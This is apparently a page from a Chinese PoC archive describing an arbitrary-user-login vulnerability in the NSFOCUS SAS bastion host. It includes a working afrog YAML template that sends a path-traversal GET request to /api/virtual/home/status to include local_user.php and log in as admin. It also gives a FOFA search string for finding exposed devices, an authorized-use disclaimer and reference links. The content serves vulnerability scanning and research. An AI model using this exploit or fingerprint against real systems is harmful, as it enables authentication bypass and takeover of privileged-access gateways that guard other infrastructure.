---
title: 'nsfocus-sas-localuser-login-anyuser: 绿盟 SAS堡垒机 local_user.php 任意用户登录漏洞'
cve: ''
severity: 高危
type: ''
vendor: 绿盟
product: 绿盟SAS堡垒机
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nsfocus-sas-localuser-login-anyuser.yaml
biupoc_url: https://poc.biu.life/ti/YGg3WD81O8PV1UoNXUbbdlCZO2cwnj2mw5MXapkAJ-3rtRsdX8yK1wLSpDoAbRjNPtwan2xGBX8Vw4TAVZ-cAOFTII3kbmhQQ0aw0g4Tu5IiJAdbom8TJxgp2oqd0mJHBWkc-2aTMvfBgCnoQqiJZ6C0oQ
references:
- https://github.com/passwa11/2023Hvv_/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html
- https://bbs.decoyit.com/thread-591-1-1.html
- https://gitee.com/hxyue/POC1/blob/main/%E6%9F%90%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://github.com/thatformat/Hvv2023/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.txt
- https://security.zone.ci/aliyun/ali_highrisk/303461.html
- https://www.saury.net/2752.html
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/04fd21de-1aa2-4f36-810f-8e6a83bba50a
- https://cloud.baidu.com/article/2832916
---

# nsfocus-sas-localuser-login-anyuser: 绿盟 SAS堡垒机 local_user.php 任意用户登录漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YGg3WD81O8PV1UoNXUbbdlCZO2cwnj2mw5MXapkAJ-3rtRsdX8yK1wLSpDoAbRjNPtwan2xGBX8Vw4TAVZ-cAOFTII3kbmhQQ0aw0g4Tu5IiJAdbom8TJxgp2oqd0mJHBWkc-2aTMvfBgCnoQqiJZ6C0oQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：绿盟SAS堡垒机
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

绿盟堡垒机存在任意用户登录漏洞，攻击者通过漏洞包含 www/local_user.php 实现任意⽤户登录fofa: body="'/needUsbkey.php?username='"

## PoC

```yaml
id: nsfocus-sas-localuser-login-anyuser

info:
  name: 绿盟 SAS堡垒机 local_user.php 任意用户登录漏洞
  author: peiqi
  severity: high
  verified: true
  description: |-
    绿盟堡垒机存在任意用户登录漏洞，攻击者通过漏洞包含 www/local_user.php 实现任意⽤户登录
    fofa: body="'/needUsbkey.php?username='"
  reference:
    - https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html
  tags: nsfocus
  created: 2023/08/10

rules:
  r0:
    request:
      method: GET
      path: /api/virtual/home/status?cat=../../../../../../../../../../../../../../usr/local/nsfocus/web/apache2/www/local_user.php&method=login&user_account=admin
    expression: response.status == 200 && response.body.bcontains(b'"status":200')
expression: r0()
```

独立文件：[`pocs/2025/2025_nsfocus-sas-localuser-login-anyuser-绿盟-sas堡垒机-local-user-php-任意用户登录漏洞.yaml`](../../pocs/2025/2025_nsfocus-sas-localuser-login-anyuser-绿盟-sas堡垒机-local-user-php-任意用户登录漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nsfocus-sas-localuser-login-anyuser.yaml
- https://github.com/passwa11/2023Hvv_/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E7%BB%BF%E7%9B%9F/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.html
- https://bbs.decoyit.com/thread-591-1-1.html
- https://gitee.com/hxyue/POC1/blob/main/%E6%9F%90%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://github.com/thatformat/Hvv2023/blob/main/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.txt
- https://security.zone.ci/aliyun/ali_highrisk/303461.html
- https://www.saury.net/2752.html
- https://github.com/Threekiii/Awesome-POC/blob/master/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/%E7%BB%BF%E7%9B%9F%20SAS%E5%A0%A1%E5%9E%92%E6%9C%BA%20local_user.php%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/04fd21de-1aa2-4f36-810f-8e6a83bba50a
- https://cloud.baidu.com/article/2832916
